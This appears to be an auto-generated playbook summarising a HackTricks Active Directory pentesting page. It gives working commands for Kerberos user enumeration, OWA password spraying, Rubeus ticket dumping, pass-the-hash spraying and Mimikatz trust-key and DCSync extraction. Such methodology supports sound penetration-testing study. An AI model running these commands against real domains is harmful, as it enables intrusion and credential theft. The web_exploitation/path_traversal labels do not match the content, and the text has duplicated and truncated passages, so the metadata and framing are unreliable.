# Active Directory Methodology

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-0210BD56E7AC37CF`
> Repository: shishirsub10/hacktricks
> Original path: windows-hardening/active-directory-methodology/README.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/windows-hardening/active-directory-methodology/README.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `path_traversal`
**Platform:** Unknown
**Difficulty:** 

## Description

Active Directory serves as a foundational technology, enabling network administrators to efficiently create and manage domains, users, and objects within a network. It is engineered to scale, facilitating the organization of an extensive number of users into manageable groups and subgroups, while controlling access rights at various levels. The structure of Active Directory is comprised of three primary layers: domains, trees, and forests. A domain encompasses a collection of objects, such as users or devices, sharing a common database. Trees are groups of these domains linked by a shared structure, and a forest represents the collection of multiple trees, interconnected through trust relationships, forming the uppermost layer of the organizational structure. Specific access and communication rights can be designated at each of these levels. Key concepts within Active Directory include:

## Concept

Active Directory serves as a foundational technology, enabling network administrators to efficiently create and manage domains, users, and objects within a network. It is engineered to scale, facilitating the organization of an extensive number of users into manageable groups and subgroups, while controlling access rights at various levels. The structure of Active Directory is comprised of three primary layers: domains, trees, and forests. A domain encompasses a collection of objects, such as users or devices, sharing a common database. Trees are groups of these domains linked by a shared structure, and a forest represents the collection of multiple trees, interconnected through trust relationships, forming the uppermost layer of the organizational structure. Specific access and communication rights can be designated at each of these levels. Key concepts within Active Directory include:

## Objective

Reproduce the documented solution for Active Directory Methodology and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Implementing deception involves setting traps, like decoy users or computers, with features such as passwords that do not expire or are marked as Trusted for Delegation. A detailed
- A practical example involves using tools like: Create-DecoyUser -UserFirstName user -UserLastName manager-uncommon -Password Pass@123 | DeployUserDeception -UserFlag PasswordNeverE
- More on deploying deception techniques can be found at Deploy-Deception on GitHub.

## Tools

nmap, gobuster, netcat, file, smbclient, crackmapexec, bloodhound, responder

## Phases

### enumeration: User enumeration

Anonymous SMB/LDAP enum: Check the pentesting SMB and pentesting LDAP pages. Kerbrute enum: When an invalid username is requested the server will respond using the Kerberos error code _KRB5KDC\_ERR\_C\_PRINCIPAL\_UNKNOWN_, allowing us to determine that the username was invalid. Valid usernames will illicit either the TGT in a AS-REP response or the error _KRB5KDC\_ERR\_PREAUTH\_REQUIRED_, indicating that the user is required to perform pre-authentication. OWA (Outlook Web Access) Server If you f

```bash
./kerbrute_linux_amd64 userenum -d lab.ropnop.com --dc {target_ip} usernames.txt #From https://github.com/ropnop/kerbrute/releases

nmap -p 88 --script=krb5-enum-users --script-args="krb5-enum-users.realm='DOMAIN'" 
Nmap -p 88 --script=krb5-enum-users --script-args krb5-enum-users.realm='',userdb=/root/Desktop/usernames.txt 

msf> use auxiliary/gather/kerberos_enumusers

crackmapexec smb dominio.es  -u '' -p '' --users | awk '{print $4}' | uniq
```

### enumeration: User enumeration (command 2)

Anonymous SMB/LDAP enum: Check the pentesting SMB and pentesting LDAP pages. Kerbrute enum: When an invalid username is requested the server will respond using the Kerberos error code _KRB5KDC\_ERR\_C\_PRINCIPAL\_UNKNOWN_, allowing us to determine that the username was invalid. Valid usernames will illicit either the TGT in a AS-REP response or the error _KRB5KDC\_ERR\_PREAUTH\_REQUIRED_, indicating that the user is required to perform pre-authentication. OWA (Outlook Web Access) Server If you f

```bash
ipmo C:\Tools\MailSniper\MailSniper.ps1
# Get info about the domain
Invoke-DomainHarvestOWA -ExchHostname [ip]
# Enumerate valid users from a list of potential usernames
Invoke-UsernameHarvestOWA -ExchHostname [ip] -Domain [domain] -UserList .\possible-usernames.txt -OutFile valid.txt
# Password spraying
Invoke-PasswordSprayOWA -ExchHostname [ip] -UserList .\valid.txt -Password Summer2021
# Get addresses list from the compromised mail
Get-GlobalAddressList -ExchHostname [ip] -UserName [domain]\[username] -Password Summer2021 -OutFile gal.txt
```

### analysis: Current Session Tickets

It's very unlikely that you will find tickets in the current user giving you permission to access unexpected resources, but you could check:

**Expected:** ## List all tickets (if not admin, only current user tickets)
.\Rubeus.exe triage
## Dump the interesting one by luid
.\Rubeus.exe dump /service:krbtgt /luid: /nowrap
[IO.File]::WriteAllBytes("ticket.kirbi", [Convert]::FromBase64String(""))

### analysis: Credentials Reuse

If you have the hash or password of a local administrator you should try to login locally to other PCs with it. {% hint style="warning" %} Note that this is quite noisy and LAPS would mitigate it. {% endhint %}

```bash
# Local Auth Spray (once you found some local admin pass or hash)
## --local-auth flag indicate to only try 1 time per machine
crackmapexec smb --local-auth {target_ip}/23 -u administrator -H 10298e182387f9cab376ecd08491764a0 | grep +
```

### privilege_escalation: Child-to-Parent forest privilege escalation

{% hint style="warning" %} There are 2 trusted keys, one for _Child --> Parent_ and another one for _Parent_ --> _Child_.\ You can the one used by the current domain them with:

Documented artifact:
Get-DomainTrust

SourceName      : sub.domain.local    --> current domain
TargetName      : domain.local        --> foreign domain
TrustType       : WINDOWS_ACTIVE_DIRECTORY
TrustAttributes : WITHIN_FOREST       --> WITHIN_FOREST: Both in the same forest
TrustDirection  : Bidirectional       --> Trust direction (2ways in this case)
WhenCreated     : 2/19/2021 1:28:00 PM
WhenChanged     : 2/19/2021 1:28:00 PM

### privilege_escalation: Child-to-Parent forest privilege escalation (command 2)

{% hint style="warning" %} There are 2 trusted keys, one for _Child --> Parent_ and another one for _Parent_ --> _Child_.\ You can the one used by the current domain them with:

```bash
Invoke-Mimikatz -Command '"lsadump::trust /patch"' -ComputerName dc.my.domain.local
Invoke-Mimikatz -Command '"lsadump::dcsync /user:dcorp\mcorp$"'
```

### analysis: External Forest Domain - One-Way (Inbound) or bidirectional

In this scenario your domain is trusted by an external one giving you undetermined permissions over it. You will need to find which principals of your domain have which access over the external domain and then try to exploit it: {% content-ref url="external-forest-domain-oneway-inbound.md" %} external-forest-domain-oneway-inbound.md {% endcontent-ref %}

```bash
Get-DomainTrust
SourceName      : a.domain.local   --> Current domain
TargetName      : domain.external  --> Destination domain
TrustType       : WINDOWS-ACTIVE_DIRECTORY
TrustAttributes :
TrustDirection  : Inbound          --> Inboud trust
WhenCreated     : 2/19/2021 10:50:56 PM
WhenChanged     : 2/19/2021 10:50:56 PM
```

### analysis: External Forest Domain - One-Way (Outbound)

In this scenario your domain is trusting some privileges to principal from a different domains. However, when a domain is trusted by the trusting domain, the trusted domain creates a user with a predictable name that uses as password the trusted password. Which means that it's possible to access a user from the trusting domain to get inside the trusted one to enumerate it and try to escalate more privileges: {% content-ref url="external-forest-domain-one-way-outbound.md" %} external-forest-domai

```bash
Get-DomainTrust -Domain current.local

SourceName      : current.local   --> Current domain
TargetName      : external.local  --> Destination domain
TrustType       : WINDOWS_ACTIVE_DIRECTORY
TrustAttributes : FOREST_TRANSITIVE
TrustDirection  : Outbound        --> Outbound trust
WhenCreated     : 2/19/2021 10:15:24 PM
WhenChanged     : 2/19/2021 10:15:24 PM
```

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `windows-hardening/active-directory-methodology/README.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/windows-hardening/active-directory-methodology/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
